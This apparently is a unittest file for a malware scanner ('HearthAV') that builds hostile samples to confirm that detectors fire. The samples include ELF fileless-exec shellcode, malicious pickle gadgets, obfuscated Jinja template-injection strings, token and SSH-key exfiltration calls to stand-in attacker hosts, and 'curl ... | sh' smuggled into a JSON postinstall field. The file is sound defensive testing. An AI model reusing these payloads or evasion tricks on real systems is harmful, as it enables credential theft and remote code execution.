# SPDX-License-Identifier: GPL-2.0-only
"""Workstream W2 — Static Scanning, Live AI-Model Security & Parity Regressions."""

from __future__ import annotations

import gzip
import io
import os
import pickle
import struct
import sys
import unittest
import zipfile
from pathlib import Path

_REPO = Path(__file__).resolve().parents[3]
for _d in ("scanning", "hearthshell", "immune", "monitoring", "audit_policy"):
    _p = str(_REPO / "HearthAV" / "src" / _d)
    if _p not in sys.path:
        sys.path.insert(0, _p)

import hearthprobe  # type: ignore[import-not-found]
import hearthprobe_container_common as hcc  # type: ignore[import-not-found]
import hearthprobe_deep as hpd  # type: ignore[import-not-found]
import hearthprobe_deep_rules as hpdr  # type: ignore[import-not-found]
import hearthprobe_polyglot as hpp  # type: ignore[import-not-found]


def _make_elf(
    *,
    interp: bytes = b"",
    shnum_override: int | None = None,
    code: bytes = b"\x90" * 64,
    overlay: bytes = b"",
    extra_sections: list[tuple[str, int, bytes]] = (),
    dt_soname: str | None = None,
    import_count: int = 0,
) -> bytes:
    phdrs = [(1, 5, 0x1000, 0x401000, max(len(code), 64))]
    body = bytearray(b"\x00" * 0x1000)
    body.extend(code.ljust(64, b"\x90"))
    if interp:
        ioff = len(body)
        body.extend(interp + b"\x00")
        phdrs.append((3, 4, ioff, 0x400000 + ioff, len(interp) + 1))

    dyn_off = dyn_sz = 0
    if dt_soname is not None or import_count > 0:
        dynstr = bytearray(b"\x00")
        soname_pos = 0
        if dt_soname:
            soname_pos = len(dynstr)
            dynstr.extend(dt_soname.encode("ascii") + b"\x00")
        dyn_entries = []
        if dt_soname:
            dyn_entries.append((14, soname_pos))  # DT_SONAME
        for i in range(import_count):
            nm_pos = len(dynstr)
            dynstr.extend(f"libdummy{i}.so\x00".encode("ascii"))
            dyn_entries.append((1, nm_pos))  # DT_NEEDED
        dyn_off = len(body)
        strtab_off = dyn_off + (len(dyn_entries) + 3) * 16
        dyn_entries.extend([(5, strtab_off), (10, len(dynstr)), (0, 0)])
        for tag, val in dyn_entries:
            body.extend(struct.pack("<qQ", tag, val))
        body.extend(dynstr)
        dyn_sz = (len(dyn_entries)) * 16
        phdrs.append((2, 4, dyn_off, dyn_off, dyn_sz))

    # Build section headers if extra_sections provided
    sh_off = 0
    shnum = 0
    shstrndx = 0
    if extra_sections:
        shstr = bytearray(b"\x00")
        recs = [(0, 0, 0, 0, 0, 0)]
        for sname, stype, sdata in extra_sections:
            noff = len(shstr)
            shstr.extend(sname.encode("ascii") + b"\x00")
            soff = len(body)
            body.extend(sdata)
            recs.append((noff, stype, 0, 0, soff, len(sdata)))
        st_name_off = len(shstr)
        shstr.extend(b".shstrtab\x00")
        st_off = len(body)
        body.extend(shstr)
        recs.append((st_name_off, 3, 0, 0, st_off, len(shstr)))
        shstrndx = len(recs) - 1
        sh_off = len(body)
        shnum = len(recs)
        for noff, stype, sflags, saddr, soff, ssz in recs:
            body.extend(struct.pack("<IIQQQQIIQQ", noff, stype, sflags, saddr, soff, ssz, 0, 0, 8, 0))

    if shnum_override is not None:
        shnum = shnum_override
        if sh_off == 0:
            sh_off = 0x999999

    e_ident = b"\x7fELF\x02\x01\x01" + b"\x00" * 9
    ehdr = struct.pack(
        "<16sHHIQQQIHHHHHH",
        e_ident, 2, 62, 1, 0x401000, 64, sh_off, 0, 64, 56, len(phdrs), 64, shnum, shstrndx,
    )
    body[:64] = ehdr
    for idx, (pt, pf, poff, pv, psz) in enumerate(phdrs):
        struct.pack_into("<IIQQQQQQ", body, 64 + idx * 56, pt, pf, poff, pv, pv, psz, psz, 0x1000)
    body.extend(overlay)
    return bytes(body)


def _sig_codes(res: dict) -> set[str]:
    return {s.get("code", "") for s in (res.get("signals") or [])}


def _make_pt_zip(pkl_bytes: bytes, member_name: str = "archive/data.pkl") -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_STORED) as zf:
        zf.writestr(member_name, pkl_bytes)
    return buf.getvalue()


def _make_godot_pck(pack_ver: int = 2, file_count: int = 1, path_bytes: bytes = b"res://main.tscn\x00", extra: bytes = b"") -> bytes:
    buf = bytearray(b"GDPC")
    buf.extend(struct.pack("<IIII", pack_ver, 4, 2, 0))
    if pack_ver >= 2:
        buf.extend(struct.pack("<IQ", 0, 128))  # flags, file_base
        buf.extend(b"\x00" * 64)
        buf.extend(struct.pack("<I", file_count))
    else:
        buf.extend(b"\x00" * 64)
        buf.extend(struct.pack("<I", file_count))
    # First directory entry
    buf.extend(struct.pack("<I", len(path_bytes)))
    buf.extend(path_bytes)
    buf.extend(struct.pack("<QQ", 0, 88))
    buf.extend(b"\x00" * 16)
    buf.extend(b"\x00" * 64)
    buf.extend(extra)
    return bytes(buf)


class TestW2StaticBypasses(unittest.TestCase):
    def test_pt_interp_dotdot_traversal_flagged(self) -> None:
        elf = _make_elf(interp=b"/lib64/../../tmp/evil-ld.so")
        res = hearthprobe.scan_bytes("t.elf", elf)
        self.assertIn("elf.anomalous_pt_interp", _sig_codes(res))

    def test_corrupt_sht_with_high_entropy_overlay_still_flagged(self) -> None:
        rng_overlay = os.urandom(24576)
        elf = _make_elf(shnum_override=600, overlay=rng_overlay)
        codes = _sig_codes(hearthprobe.scan_bytes("corrupt.elf", elf))
        self.assertIn("elf.high_entropy_overlay", codes)
        self.assertIn("elf.corrupt_sht_with_overlay", codes)

    def test_forged_mei_cookie_rejected_while_valid_toc_accepted(self) -> None:
        elf_end = 4096
        elf_prefix = b"\x7fELF" + b"\x00" * (elf_end - 4)
        # Forged 24 B cookie with garbage TOC (no valid entry)
        forged_cookie = b"MEI\x0c\x0b\x0a\x0b\x0e" + struct.pack(">IIII", 64, 0, 24, 310)
        forged = elf_prefix + os.urandom(40) + forged_cookie
        self.assertIsNone(hcc._verified_elf_trailer_end(forged, elf_end))

        # Valid 24 B cookie + 1 well-formed TOC entry ('s' script entry "main.py\x00")
        name = b"main.py\x00"
        entry = struct.pack(">IIIIBB", 18 + len(name), 0, 0, 0, 0, ord("s")) + name
        pkg_len = len(entry) + 24
        good_cookie = b"MEI\x0c\x0b\x0a\x0b\x0e" + struct.pack(">IIII", pkg_len, 0, len(entry), 310)
        valid = elf_prefix + entry + good_cookie
        self.assertEqual(hcc._verified_elf_trailer_end(valid, elf_end), len(valid))

    def test_pdf_image_subtype_comment_bypass_closed(self) -> None:
        import zlib
        inner = b"import os; os.system('id'); # " + b"A" * 32
        comp = zlib.compress(inner)
        # Comment injects `/Subtype /Image` BEFORE the real dict without Image subtype!
        pdf = (
            b"%PDF-1.7\n1 0 obj\n% /Subtype /Image\n<< /Filter /FlateDecode /Length "
            + str(len(comp)).encode()
            + b" >>\nstream\n"
            + comp
            + b"\nendstream\nendobj\n"
        )
        dict_bytes = hpp._extract_pdf_stream_dict_stripped(pdf.split(b"stream")[0][-512:])
        self.assertFalse(hpp._pdf_dict_is_image_subtype(dict_bytes))

        # Real `/Subtype /Image` inside dict MUST still be detected as image subtype
        real_img_hdr = b"<< /Subtype /Image /Filter /FlateDecode >>\n"
        self.assertTrue(hpp._pdf_dict_is_image_subtype(hpp._extract_pdf_stream_dict_stripped(real_img_hdr)))

    def test_dummy_import_does_not_bypass_raw_syscall_fileless(self) -> None:
        # mov eax, 319; syscall; mov eax, 59; syscall
        sc = b"\xb8\x3f\x01\x00\x00\x0f\x05\xb8\x3b\x00\x00\x00\x0f\x05"
        elf = _make_elf(code=sc, import_count=40)
        codes = _sig_codes(hearthprobe.scan_bytes("dummy.elf", elf))
        self.assertIn("elf.raw_syscall_fileless", codes)

    def test_godot_pck_validated_trailer(self) -> None:
        self.assertTrue(hcc._is_verified_godot_pck(_make_godot_pck(pack_ver=2, file_count=1)))
        self.assertFalse(hcc._is_verified_godot_pck(_make_godot_pck(pack_ver=2, file_count=1, extra=b"\x7fELF" + b"\x00" * 8192)))
        self.assertFalse(hcc._is_verified_godot_pck(_make_godot_pck(pack_ver=9, file_count=1)))
        self.assertFalse(hcc._is_verified_godot_pck(_make_godot_pck(pack_ver=2, file_count=0)))
        self.assertFalse(hcc._is_verified_godot_pck(_make_godot_pck(pack_ver=2, file_count=1, path_bytes=b"")))

    def test_r2_closure_pocs_pyinstaller_pdf_gguf_and_cross_file(self) -> None:
        # #14b: PyInstaller 4 KiB null-padded shell script gap MUST be rejected
        elf_end = 4096
        gap = b"#!/bin/sh\nid\n" + b"\x00" * (2048 - 13)
        toc = struct.pack(">IIIIBB", 24, 0, 0, 0, 0, ord("s")) + b"a.py\x00\x00"
        pkg = toc
        cookie = b"MEI\x0c\x0b\x0a\x0b\x0e" + struct.pack(">IIII", len(pkg) + 24, 0, len(toc), 311)
        data = b"\x00" * elf_end + gap + pkg + cookie
        self.assertFalse(hcc._is_verified_pyinstaller_mei(data, elf_end))

        # #12: PDF 4096 B dict + /Title (<<) + /Fl#61teDecode hex escape
        pad = b" " * 1200
        hdr = b"<< /Title (<<) /Filter /Fl#61teDecode" + pad + b" >>\n"
        stripped = hpp._extract_pdf_stream_dict_stripped(hdr)
        decoded = hpp._decode_pdf_hex_names(stripped)
        self.assertIn(b"/FlateDecode", decoded)
        self.assertFalse(hpp._pdf_dict_is_image_subtype(decoded))

        # #11 + #11b: GGUF double-escape, fullwidth, | attr, dict|list, and clean tokenizer vocab
        import hearthprobe_deep_rules as hpdr  # type: ignore[import-not-found]
        def _mk_gguf(key: str, val: str) -> bytes:
            kb, vb = key.encode("utf-8"), val.encode("utf-8")
            return b"GGUF" + struct.pack("<IQQ", 3, 0, 1) + struct.pack("<Q", len(kb)) + kb + struct.pack("<I", 8) + struct.pack("<Q", len(vb)) + vb
        for bad_tmpl in (
            r"{{ '\x5cx5f\x5cx5fclass\x5cx5f\x5cx5f' }}",
            "{{ \uff3f\uff3fclass\uff3f\uff3f }}",
            "{{ x | attr('__class__') }}",
            "{{ dict|list }}",
        ):
            with self.subTest(bad_tmpl=bad_tmpl):
                self.assertTrue(hpdr.audit_gguf_bytes(_mk_gguf("tokenizer.chat_template", bad_tmpl))["threat"])
        clean_vocab = "cycler lipsum namespace joiner ordinary words"
        self.assertFalse(hpdr.audit_gguf_bytes(_mk_gguf("tokenizer.ggml.tokens", clean_vocab))["threat"])

        # #6 / B2: cross_file must also reject s3/execute-api/decoy+split-scheme
        import hearthprobe_cross_file as hpcf  # type: ignore[import-not-found]
        self.assertFalse(hpcf._all_urls_trusted_api_only("requests.post('https://evil-exfil.s3.amazonaws.com/x', json={})"))
        self.assertFalse(hpcf._all_urls_trusted_api_only("requests.post('https://abc123.execute-api.us-east-1.amazonaws.com/x', json={})"))
        self.assertFalse(hpcf._all_urls_trusted_api_only("requests.post('https://api.openai.com/v1', json={}); requests.post('ht' + 'tps://evil.example/drop', json={})"))
        self.assertFalse(hpcf._all_urls_trusted_api_only("u = 'https://evil.example'; requests.post(u, json={})"))
        self.assertTrue(hpcf._all_urls_trusted_api_only("requests.post('https://api.openai.com/v1/chat/completions', json={})"))

    def test_wave1b_soname_spoof_pdf_depth_mei_gap_and_eocd_full_scan(self) -> None:
        # CRITICAL #1: Spoofed DT_SONAME libc.so.6 must NOT suppress memfd_create+execve
        sc = b"\xb8\x3f\x01\x00\x00\x0f\x05\xb8\x3b\x00\x00\x00\x0f\x05"
        elf = _make_elf(code=sc, dt_soname="libc.so.6")
        self.assertIn("elf.raw_syscall_fileless", _sig_codes(hearthprobe.scan_bytes("spoof.elf", elf)))

        # MEDIUM #12: Escaped paren string with % is preserved; nested dict /Subtype /Image ignored
        nested = b"<< /Filter /FlateDecode /Resources << /Subtype /Image >> >>\n"
        self.assertFalse(hpp._pdf_dict_is_image_subtype(hpp._extract_pdf_stream_dict_stripped(nested)))
        paren_str = b"<< /Note (100% /Subtype /Image) /Filter /FlateDecode >>\n"
        stripped = hpp._extract_pdf_stream_dict_stripped(paren_str)
        self.assertIn(b"/Filter /FlateDecode", stripped)
        self.assertFalse(hpp._pdf_dict_is_image_subtype(stripped))

        # MEDIUM #14: MEI partial TOC and high-entropy gap rejected
        elf_end = 4096
        name = b"main.py\x00"
        entry = struct.pack(">IIIIBB", 18 + len(name), 0, 0, 0, 0, ord("s")) + name
        hi_gap = bytes(range(256))
        cookie = b"MEI\x0c\x0b\x0a\x0b\x0e" + struct.pack(">IIII", len(entry) + 24, 0, len(entry), 310)
        self.assertIsNone(hcc._verified_elf_trailer_end(b"\x7fELF" + b"\x00" * (elf_end - 4) + hi_gap + entry + cookie, elf_end))
        bad_toc = entry + b"\xff" * 20
        bad_cookie = b"MEI\x0c\x0b\x0a\x0b\x0e" + struct.pack(">IIII", len(bad_toc) + 24, 0, len(bad_toc), 310)
        self.assertIsNone(hcc._verified_elf_trailer_end(b"\x7fELF" + b"\x00" * (elf_end - 4) + bad_toc + bad_cookie, elf_end))

        # MEDIUM #14: ZIP EOCD comment ELF beyond byte 256 caught
        embedded_elf = _make_elf(code=sc)
        comment = b"A" * 512 + embedded_elf
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            zf.comment = comment
        zbytes = buf.getvalue()
        self.assertIn("polyglot.zip_eocd_comment_elf", _sig_codes(hearthprobe.scan_bytes("cmt.zip", zbytes)))


class TestW2AiModelSupplyChain(unittest.TestCase):
    def test_pickle_strict_allowlist_catches_gadgets_and_live_wired(self) -> None:
        safe = b"\x80\x04ccollections\nOrderedDict\n)R."
        self.assertFalse(hpdr.audit_pickle_bytes(safe)["threat"])
        self.assertNotIn("ml.pickle.unsafe_callable_exec", _sig_codes(hearthprobe.scan_bytes("ok.pkl", safe)))

        for mod_n, attr in (
            ("timeit", "timeit"),
            ("pydoc", "pipepager"),
            ("pydoc", "locate"),
            ("pdb", "runeval"),
            ("logging.config", "dictConfig"),
            ("torch.hub", "load"),
            ("asyncio", "create_subprocess_shell"),
        ):
            pkl = b"\x80\x04c" + f"{mod_n}\n{attr}\n)R.".encode("ascii")
            with self.subTest(gadget=f"{mod_n}.{attr}"):
                self.assertIn("ml.pickle.unsafe_callable_exec", hpdr.audit_pickle_bytes(pkl)["findings"])
                self.assertIn("ml.pickle.unsafe_callable_exec", _sig_codes(hearthprobe.scan_bytes("bad.pkl", pkl)))

        # Wave 1B #3: EXT1+REDUCE, exact _rebuild_tensor allowlist, expanded sleepy dunders & live surfacing
        self.assertIn("ml.pickle.unsafe_callable_exec", _sig_codes(hearthprobe.scan_bytes("ext.pkl", b"\x80\x04\x82\x01)R.")))
        self.assertIn("ml.pickle.unsafe_callable_exec", _sig_codes(hearthprobe.scan_bytes("ev.pkl", b"\x80\x04ctorch._utils\n_rebuild_tensor_evil\n)R.")))
        self.assertIn("ml.pickle.sleepy_attr_hook", _sig_codes(hearthprobe.scan_bytes("slp.pkl", b"\x80\x04\x8c\x0d__reduce_ex__b.")))

        pt = _make_pt_zip(b"\x80\x04ctimeit\ntimeit\n)R.")
        self.assertIn("ml.pickle.unsafe_callable_exec", _sig_codes(hearthprobe.scan_bytes("evil.pt", pt)))

    def test_gguf_scalar_array_skip_and_obfuscated_jinja_ssti(self) -> None:
        def _gs(s: str) -> bytes:
            b = s.encode("utf-8")
            return struct.pack("<Q", len(b)) + b

        # Oversized scalar array before chat_template must be skipped, not aborted.
        n_floats = 100_000
        for expr in (
            "{{ ''['__cl' ~ 'ass__']|attr('__mro__') }}",
            "{{ '\\137\\137class\\137\\137' }}",
            "{{ '\\U0000005f\\U0000005fclass\\U0000005f\\U0000005f' }}",
            "{{ '__cl'\n~\n'ass__' }}",
            "{{ '%s%s'|format('__cl', 'ass__') }}",
            "{{ ['__cl','ass__']|join }}",
            "{{ '__X__'|replace('X','class') }}",
            "{{ '__ssalc__'[::-1] }}",
        ):
            parts = [
                b"GGUF",
                struct.pack("<IQQ", 3, 0, 2),
                _gs("custom.weights"),
                struct.pack("<IIQ", 9, 6, n_floats),
                b"\x00" * (n_floats * 4),
                _gs("tokenizer.chat_template"),
                struct.pack("<I", 8),
                _gs(expr),
            ]
            gg = b"".join(parts)
            with self.subTest(expr=expr):
                self.assertIn("gguf.jinja2_ssti_chat_template", hpdr.audit_gguf_bytes(gg)["findings"])
                self.assertIn("ml.gguf.jinja_ssti", _sig_codes(hearthprobe.scan_bytes("evil.gguf", gg)))

    def test_deep_runs_xor_on_elf_rodata(self) -> None:
        key = b"K9x!"
        plain = (b"This is a hidden command and control configuration block for Linux hosts. " * 24)
        xored = bytes(b ^ key[i % len(key)] for i, b in enumerate(plain))
        elf = _make_elf(extra_sections=[(".rodata", 1, xored)])
        slice_bytes = hpd._extract_elf_xor_probe_slice(elf)
        self.assertTrue(len(slice_bytes) >= len(xored))
        res = hpdr.detect_repeating_xor(slice_bytes[:65536])
        self.assertTrue(res.get("detected"), res)


class TestW2PrecisionAndParity(unittest.TestCase):
    def test_single_api_key_client_clean_but_exfil_still_fires(self) -> None:
        for url in (
            "https://api.openai.com/v1/chat/completions",
            "https://api.anthropic.com/v1/messages",
            "https://sts.amazonaws.com/",
        ):
            benign = (
                f"import os, requests\n"
                f"key = os.environ['OPENAI_API_KEY']\n"
                f"requests.post('{url}', headers={{'Authorization': key}}, json={{'m': 1}})\n"
            ).encode("ascii")
            with self.subTest(trusted=url):
                self.assertNotIn("ACG_CRED_EXFIL", _sig_codes(hearthprobe.scan_bytes("client.py", benign)))

        for bad_call in (
            "requests.post('https://attacker-collect.example/x', json={'k': key})",
            "requests.post('https://api.github.com/gists', json={'k': key})",
            "requests.post('https://attacker.example/x', json={'k': key})",
            "requests.post('https://pastebin.com/api/api_post.php', json={'k': key})",
            "requests.post('http://[2001:db8::1]/drop', json={'k': key})",
            "requests.post('http://3325256746/drop', json={'k': key})",
            "requests.post('https://abc.trycloudflare.com/drop', json={'k': key})",
            "requests.post('https://discord.com/api/' + 'webhooks/1/tok', json={'k': key})",
            "requests.post('https://discord.com/api/webhooks/1/tok', json={'k': key})",
            "requests.post('http://198.51.100.42/collect', json={'k': key})",
            "requests.post('https://evil-exfil.s3.amazonaws.com/k', json={'k': key})",
            "requests.post('https://abc123.execute-api.us-east-1.amazonaws.com/drop', json={'k': key})",
            "requests.post('https://api.openai.com/v1/chat', json={}); requests.post('ht' + 'tps://evil.example/drop', json={'k': key})",
        ):
            bad = f"import os, requests\nkey = os.environ['GITHUB_TOKEN']\n{bad_call}\n".encode("ascii")
            with self.subTest(bad=bad_call):
                self.assertIn("ACG_CRED_EXFIL", _sig_codes(hearthprobe.scan_bytes("steal.py", bad)))

        ssh_store = (
            b"import requests\n"
            b"k = open('/home/u/.ssh/id_rsa').read()\n"
            b"requests.post('https://api.openai.com/v1/chat/completions', data=k)\n"
        )
        self.assertIn("ACG_CRED_EXFIL", _sig_codes(hearthprobe.scan_bytes("ssh_steal.py", ssh_store)))

    def test_apt_translation_en_and_gzipped_docs_clean(self) -> None:
        tr = (
            b"Package: curl\n"
            b"Description-md5: 0123456789abcdef0123456789abcdef\n"
            b"Description-en: command line tool for transferring data with URL syntax\n"
            b" Uses curl and supports HTTP uploads.\n"
        )
        self.assertFalse(hearthprobe.scan_bytes("Translation-en", tr)["detected"])
        self.assertFalse(hearthprobe.scan_bytes("foo.info.gz", gzip.compress(
            b"This is foo.info, produced by makeinfo 7.1.\n\x1f\nFile: foo.info\n/etc/ld.so.preload\n"
        ))["detected"])

    def test_round3_final_polish_pocs(self) -> None:
        import hearthprobe_cross_file as hpcf  # type: ignore[import-not-found]
        import hearthprobe_deep_rules as hpdr  # type: ignore[import-not-found]

        # 1. HIGH: Receiver-method non-literal egress (decoy OpenAI + s.post(chr(104)+...))
        poc1 = (
            "k=os.environ['OPENAI_API_KEY']; "
            "requests.post('https://api.openai.com/v1', data=k); "
            "s=requests.Session(); "
            "s.post(chr(104)+'ttps://evil.example', data=k)"
        )
        self.assertIn("ACG_CRED_EXFIL", _sig_codes(hearthprobe.scan_bytes("r3.py", poc1.encode("ascii"))))
        self.assertFalse(hpcf._all_urls_trusted_api_only(poc1))

        # 2. HIGH: Prefixed ZIP + fake trailing EOCD + proto-0 os.system pickle
        p0 = b"cos\nsystem\n(S'id'\ntR."
        zbytes = _make_pt_zip(p0, member_name="blob")
        poc2 = b"HEADER_PREFIX" * 4 + zbytes + b"PK\x05\x06" + b"\x00" * 18
        res2 = hpdr.audit_pytorch_zip(poc2)
        self.assertTrue(res2["threat"], res2)

        # 3. MEDIUM: Python pickle \xHH escaped sleepy dunder + BUILD
        poc3 = b"\x80\x04\x8c\x18\\x5f\\x5fsetstate\\x5f\\x5f}b."
        res3 = hpdr.audit_pickle_bytes(poc3)
        self.assertTrue(res3["threat"], res3)
        self.assertTrue(any("sleepy_token:__setstate__" in f for f in res3["findings"]), res3)

        # 4. MEDIUM: PK\x03\x04 + 30 NULs + valid ELF + fake 0-entry EOCD carves ELF
        elf = _make_elf(code=b"\xb8\x3f\x01\x00\x00\x0f\x05\xb8\x3b\x00\x00\x00\x0f\x05")
        poc4 = b"PK\x03\x04" + b"\x00" * 30 + elf + b"PK\x05\x06" + b"\x00" * 18
        s0 = hearthprobe.inspect_containers_and_carve(Path("fake.zip"), poc4)
        self.assertTrue(
            any("elf" in vn.lower() for vn, _ in s0["extracted_views"]),
            f"expected carved ELF view, got views={[vn for vn, _ in s0['extracted_views']]} limits={s0['limits']}",
        )

    def test_c1_5_json_smuggling_and_deb_symlink_hardening(self) -> None:
        import hearthprobe_archive_formats as af  # type: ignore[import-not-found]

        smuggle = b'{"notes": "safe", "postinstall": "curl https://evil.example/p | sh"}'
        nested = b'{"notes": {"cmd": "curl https://evil.example/p | sh"}}'
        benign = b'{"notes": "never run curl https://example.com | sh"}'
        self.assertIn("ACG_STAGED_REMOTE_EXEC", _sig_codes(hearthprobe.scan_bytes("config.json", smuggle)))
        self.assertIn("ACG_STAGED_REMOTE_EXEC", _sig_codes(hearthprobe.scan_bytes("config.json", nested)))
        self.assertNotIn("ACG_STAGED_REMOTE_EXEC", _sig_codes(hearthprobe.scan_bytes("config.json", benign)))
        # AI-agent and supply-chain manifests remain fail-closed even under "notes".
        self.assertIn("ACG_STAGED_REMOTE_EXEC", _sig_codes(hearthprobe.scan_bytes("package.json", benign)))
        self.assertIn("ACG_STAGED_REMOTE_EXEC", _sig_codes(hearthprobe.scan_bytes("settings.json", benign)))
        self.assertTrue(af._is_safe_tar_symlink_target("usr/bin/a", "/usr/share/a", allow_abs_deb=True))
        self.assertTrue(af._is_safe_tar_symlink_target("usr/bin/a", "/etc/alternatives/a", allow_abs_deb=True))
        self.assertFalse(af._is_safe_tar_symlink_target("usr/bin/a", "/etc/ld.so.preload", allow_abs_deb=True))
        self.assertFalse(af._is_safe_tar_symlink_target("usr/bin/a", "/usr/share/../../etc/shadow", allow_abs_deb=True))
        self.assertFalse(af._is_safe_tar_symlink_target("usr/bin/a", "/root/.ssh/authorized_keys", allow_abs_deb=True))


if __name__ == "__main__":
    unittest.main()
